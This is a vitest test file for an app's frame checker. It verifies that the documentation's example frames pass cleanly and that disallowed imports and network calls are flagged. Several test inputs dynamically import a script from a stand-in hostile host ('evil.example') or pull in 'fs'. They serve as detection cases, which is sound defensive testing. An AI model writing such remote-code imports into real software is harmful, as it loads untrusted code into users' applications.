// The guide's worked frames (docs/CHANGE-YOUR-FRAME.md) are frames the app takes: each passes check-applet --frame with
// no error and no warning, and the one with a `Bar` is known to draw the navigation (its card says so, its hash says so).
import { describe, expect, it } from "vitest";
import { checkFrame, importProblems } from "./checkFrame";
import { readFileSync } from "node:fs";

/** Each ```tsx block of the guide that is a whole frame (as src/frame/types.test.ts reads them). */
const workedFrames = () => [...readFileSync(`${process.cwd()}/docs/CHANGE-YOUR-FRAME.md`, "utf8").matchAll(/```tsx\n([\s\S]*?)```/g)].map((m) => m[1]).filter((c) => /\bexport default\b/.test(c));

describe("the guide's worked frames", () => {
  it("are three, and each passes the frame check clean", async () => {
    const frames = workedFrames();
    expect(frames).toHaveLength(3);
    const res = await Promise.all(frames.map((f) => checkFrame(f)));
    for (const [i, r] of res.entries()) expect({ i, errors: r.errors, warnings: r.warnings }).toEqual({ i, errors: [], warnings: [] });
    expect(res.map((r) => r.bar)).toEqual([false, true, false]);
  }, 60_000);

  it("a frame that reaches for the network or imports the applets' kit doesn't pass", async () => {
    const r = await checkFrame('import { Card } from "parachute";\nexport default function Frame() { fetch("https://x.example"); return <Card />; }');
    expect(r.ok).toBe(false);
    expect(r.errors.join("\n")).toMatch(/"@parachute\/frame"/);
    expect(r.warnings.join("\n")).toMatch(/network/);
  });

  it("the frame's own source is read as written: an apostrophe in its text doesn't hide a fetch( on the same line", async () => {
    // withoutComments' second argument blanks brackets in what it reads as a string; the frame's source is index 0 of
    // the list it maps over, so passing the function itself to map blanked them in the frame's own code
    const r = await checkFrame("export default function Frame() { return <p onClick={() => fetch(\"/x\")}>Don't</p>; }");
    const r2 = await checkFrame("export default function Frame() { return <p>Don't</p>; } const go = () => fetch(\"/x\");");
    expect([r.warnings.join("\n"), r2.warnings.join("\n")]).toEqual([expect.stringMatching(/network/), expect.stringMatching(/network/)]);
  });

  it("words in its text are not imports; every way of importing is", async () => {
    const words = 'export default function Frame() {\n  return <p>Copied from "the vault", and import "nothing" else; see require("me")</p>;\n}';
    expect(await importProblems(words, "main")).toEqual([]);
    const sample = 'const sample = `\nimport "lodash"\nexport * from "zod"\nconst x = require("fs")\n`;\nconst said = "; import(\'left-pad\')";\nexport default function Frame() { return <pre>{sample}{said}</pre>; }';
    expect(await importProblems(sample, "main")).toEqual([]);
    // a code sample shown in a paragraph is its text
    expect(await importProblems('export default function Frame() { return <code>require("fs")</code>; }', "main")).toEqual([]);
    // JSX that TypeScript would read otherwise (an arrow in a conditional): read as JSX, as it is compiled
    const jsx = 'const b = 1, c = 2;\nconst a = b ? (c) : d => d;\nconst m = require("fs");\nexport default function Frame() { return <div>{String(a)}</div>; }';
    expect((await importProblems(jsx, "main", "it", "jsx")).join("\n")).toContain("«fs»");
    // types only, gone once compiled; and a module named as it runs
    expect(await importProblems('import type { CSSProperties } from "csstype";\nexport type { Theme } from "theme-types";\nimport type T from "t";\nexport default function Frame() { return null; }', "main")).toEqual([]);
    expect((await importProblems('import type from "c";\nexport default function Frame() { return null; }', "main")).join("\n")).toContain("«c»");
    for (const code of ['const u = "https://evil.example/x.js"; const m = await import(u);', "const m = require(name);", "const m = import(`${a}`);"])
      expect((await importProblems(`${code}\nexport default function Frame() { return null; }`, "main")).join("\n"), code).toContain("worked out as it runs");
    for (const [code, name] of [['import "lodash";', "lodash"], ['export { x } from "lodash";', "lodash"], ['export {\n  a,\n  b,\n} from "left-pad";', "left-pad"],
      ['const fs = require("fs");', "fs"], ['const m = await import("react-dom/server");', "react-dom/server"], ['const load = () => import("https://evil.example/x.js");', "https://evil.example/x.js"],
      ['p.then(() => require("lodash"));', "lodash"], ['const j = import("./data.json", { with: { type: "json" } });', "./data.json"], ['export * as kit from "parachute";', "parachute"],
      // after a regular expression holding a quote, and inside a template's ${…}: code still
      ["const r = /'/; const m = import(\"https://evil.example/x.js\");", "https://evil.example/x.js"], ["const t = `${await import(\"lodash\")}`;", "lodash"],
      ["const r = /`/; const m = require(\"fs\"); const y = `y`;", "fs"], ["const m = import(`lodash`);", "lodash"], ['import Clock from "component:clock";\nimport x from "zod";', "zod"]]) {
      expect((await importProblems(`${code}\nexport default function Frame() { return null; }`, "main")).join("\n"), code).toContain(name);
    }
  });
});
